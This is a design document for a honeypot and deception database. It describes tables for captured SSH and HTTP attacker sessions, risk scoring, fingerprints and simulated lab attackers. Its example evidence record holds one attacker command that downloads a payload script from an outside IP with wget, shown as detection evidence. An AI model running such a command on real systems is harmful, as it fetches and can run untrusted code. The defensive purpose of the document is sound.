# CyberTrap database design

SQLite file: `database/cybertrap.db` (override with `CYBERTRAP_DB`). Fourteen analysis
tables plus five lab/ingest tables and `schema_migrations`, created and migrated
automatically by the pipeline (`python3 -m backend.migrations`). JSON columns hold UTF-8 JSON text and
are decoded by the API.

## Entity relationships

```mermaid
erDiagram
    sessions ||--o{ events : contains
    sessions ||--o| risk_assessments : "rule risk"
    sessions ||--o| combined_risk : "final risk"
    sessions ||--o| device_fingerprints : fingerprint
    sessions ||--o| geolocations : "IP estimate"
    sessions ||--o| attack_chains : chain
    attack_chains ||--o{ attack_chain_events : stages
    events ||--o| attack_chain_events : classified
    sessions ||--o| behavior_profiles : profile
    behavior_profiles ||--o{ session_similarities : "compared (a, b)"
    sessions ||--o| ml_results : "ML score"
    http_sessions ||--o{ deception_events : contains
    http_sessions ||--o| deception_assessments : "decoy risk"
    sessions }o..o{ http_sessions : "same source_ip within 24h (possible correlation)"
    lab_runs ||--o{ lab_attackers : "simulated attackers"
    lab_attackers |o--o{ sessions : "lab_attacker_id (nullable)"
    lab_attackers |o--o{ http_sessions : "lab_attacker_id (nullable)"
    ingress_connections }o..o| sessions : "upstream_ip:port = Cowrie src_ip:src_port"
    ingress_connections }o..o| http_sessions : "upstream_ip:port = decoy src_port"
```

The dotted link is not a foreign key: SSH and HTTP sessions are correlated at query time by
`source_ip` (rule engine, deception engine, `/api/sessions/:id` → `related`).

## SSH capture

| Table | Key | Columns | Notes |
|---|---|---|---|
| `sessions` | `session_id` PK | source_ip, service ('SSH'), first_seen, last_seen | One row per Cowrie session. |
| `events` | `id` PK, `event_key` UNIQUE | session_id → sessions, source_ip, event_type, username, command, client_version, timestamp, hassh, details (JSON) | `event_key` = SHA-256 of the event's core fields, so re-imports are ignored. `details` holds kex algorithms, terminal size, download URL. **Passwords are never stored.** |

## Intelligence

| Table | Key | Columns |
|---|---|---|
| `device_fingerprints` | `session_id` PK | source_ip, protocol, client_family, client_version, hassh, fingerprint_id, operating_system ('Unknown'), physical_device ('Unknown'), mac_address (NULL), fingerprint_basis, kex_algorithms, host_key_algorithms, encryption_algorithms, mac_algorithms, compression_algorithms, terminal_size, characteristics |
| `geolocations` | `session_id` PK | source_ip, ip_type, country, country_code, region, city, latitude, longitude, accuracy_radius (km), asn, organization, geo_status ('Estimated' only for public IPs), asn_status, provider, lookup_time |
| `attack_chains` | `session_id` PK | start_time, end_time, duration_seconds, total_events, failed_logins, successful_logins, command_count, unique_usernames, stage_count, stages (JSON), summary, session_status, updated_at |
| `attack_chain_events` | `id` PK, UNIQUE(session_id, event_id) | session_id → attack_chains, event_id → events, sequence_number, event_time, stage, description |
| `behavior_profiles` | `session_id` PK | feature_vector (JSON, 9 features), command_sequence (JSON), username_set (JSON), activity_sequence (JSON), behavior_signature, behavior_patterns (JSON), updated_at |
| `session_similarities` | `id` PK, UNIQUE(session_a, session_b), CHECK(session_a < session_b) | similarity_score, numerical_similarity, command_similarity, username_similarity, activity_similarity (all 0–100), technical_match, similarity_level, compared_at |

## Detection

| Table | Key | Columns |
|---|---|---|
| `risk_assessments` | `id` PK, `session_id` UNIQUE | risk_score (rules, capped 100), risk_level, explanation (JSON reasons), evidence (JSON per-rule evidence), assessed_at |
| `ml_results` | `session_id` PK | model_version, decision_score (signed; < 0 unusual), is_anomaly, explanation, top_features (JSON), data_origin ('synthetic'), updated_at |
| `combined_risk` | `session_id` PK | rule_score, ml_points (NULL when no model), risk_score, risk_level, reasons (JSON), evidence (JSON), updated_at |

## HTTP deception

| Table | Key | Columns |
|---|---|---|
| `http_sessions` | `session_id` PK ('HTTP_…') | source_ip, user_agent, first_seen, last_seen |
| `deception_events` | `event_key` PK | session_id → http_sessions, event_type, event_time, details (JSON: method, path, filename, level…) |
| `deception_assessments` | `session_id` PK | total_events, decoy_accesses, unique_decoys, honeytoken_triggers, max_deception_level, risk_score, risk_level, reasons (JSON), evidence (JSON), updated_at |

## Lab runs, attackers and ingress (migrations 1–5)

| Table | Key | Columns | Notes |
|---|---|---|---|
| `schema_migrations` | `version` PK | name, applied_at | One row per applied migration; re-running is a no-op. |
| `lab_runs` | `id` PK (`RUN_<UTC time>_<hex>`) | name, scenario, started_at, ended_at, status (`running/completed/failed/unknown`, CHECK), description, created_at | One row per `simulate_attackers.sh` run or remote-access session. |
| `lab_attackers` | `id` PK (`<run>-A`, `<run>-REMOTE`) | lab_run_id → lab_runs, attacker_name, attacker_type, source_ip, source_identifier (container), simulation_profile, client_fingerprint, first_seen, last_seen, metadata_json; UNIQUE(lab_run_id, attacker_name) | A **simulation identity** (or the approved demo laptop), never a real person. |
| `sessions` + `http_sessions` | new nullable columns | `lab_attacker_id` → lab_attackers, `gateway_ip` | Linked only when the session's source IP equals the attacker's reported IP **and** it started inside the attacker's active window (±10 s), and exactly one attacker matches. `gateway_ip` is set when the real client address came from the ingress log. |
| `ingress_connections` | `conn_key` PK | service (`SSH/HTTP`, CHECK), client_ip, client_port, upstream_ip, upstream_port, opened_at, closed_at, status, bytes_in, bytes_out | From `logs/ingress_connections.json`. Matched to a session when `upstream_ip:upstream_port` equals the honeypot's recorded source and the connection opened within 120 s. |
| `ingest_state` | `path` PK | size, offset, checksum, updated_at | Read position per log file for live collection; a changed beginning or a shorter file triggers a full (deduplicated) re-read. |

Indexes added: `lab_attackers(lab_run_id)`, `lab_attackers(source_ip, first_seen)`,
`sessions(lab_attacker_id)`, `http_sessions(lab_attacker_id)`,
`ingress_connections(upstream_ip, upstream_port, opened_at)`, `ingress_connections(client_ip)`,
`events(timestamp)`, `sessions(last_seen)`, `http_sessions(last_seen)`, `deception_events(event_time)`.

### Lab manifest (`logs/lab_manifest.jsonl`)

```json
{"type": "run", "run_id": "RUN_20261130T120000Z_1a2b", "name": "Lab run", "scenario": "all", "status": "running", "started_at": "..."}
{"type": "attacker", "run_id": "RUN_20261130T120000Z_1a2b", "attacker_id": "RUN_20261130T120000Z_1a2b-C",
 "attacker_name": "Attacker C", "profile": "reconnaissance", "source_ip": "172.20.0.9",
 "container": "cybertrap_attacker_run_..._c", "client_fingerprint": "SSH-2.0-PuTTY_Release_0.81",
 "first_seen": "...", "last_seen": "...", "metadata": {"failed_logins": 1, "commands": 8}}
```

`source_ip` is the address the attacker's own socket used, not a guess.

## Evidence JSON format

```json
[
  {
    "rule": "tool_download",
    "title": "Attempt to download tools or payloads",
    "points": 25,
    "evidence": ["10:02:14 $ wget http://198.51.100.23/payload.sh", "10:02:14 download event recorded"]
  }
]
```

## Event types

| Source | Event types |
|---|---|
| Cowrie | cowrie.session.connect, cowrie.client.version, cowrie.client.kex, cowrie.client.size, cowrie.session.params, cowrie.login.failed, cowrie.login.success, cowrie.command.input, cowrie.command.failed, cowrie.session.file_download, cowrie.session.file_upload, cowrie.log.closed, cowrie.session.closed |
| HTTP decoy | http.session.connect, http.portal.visited, http.robots.requested, http.probe.suspicious, http.admin.login_attempt, http.deception.changed, http.decoy.accessed, http.decoy.denied, http.decoy.missing, http.token.premature, http.honeytoken.triggered, http.token.invalid, http.request.unknown |

## Migrations

Versioned migrations (`backend/migrations.py`, tracked in `schema_migrations`) only add
tables, nullable columns and indexes; existing sessions, events, risk assessments,
fingerprints, GeoIP records and attack chains are never modified or deleted by them.
`python3 -m backend.migrations --status` lists applied versions.

Older databases are also upgraded in place with `ALTER TABLE … ADD COLUMN` (`backend/database.py: ensure_column`).
No data is deleted. New columns: `events.details`, `risk_assessments.evidence`, `combined_risk.evidence`,
`deception_assessments.evidence`, `ml_results.top_features`, `ml_results.data_origin`,
`behavior_profiles.behavior_patterns`, and seven `device_fingerprints` algorithm columns.
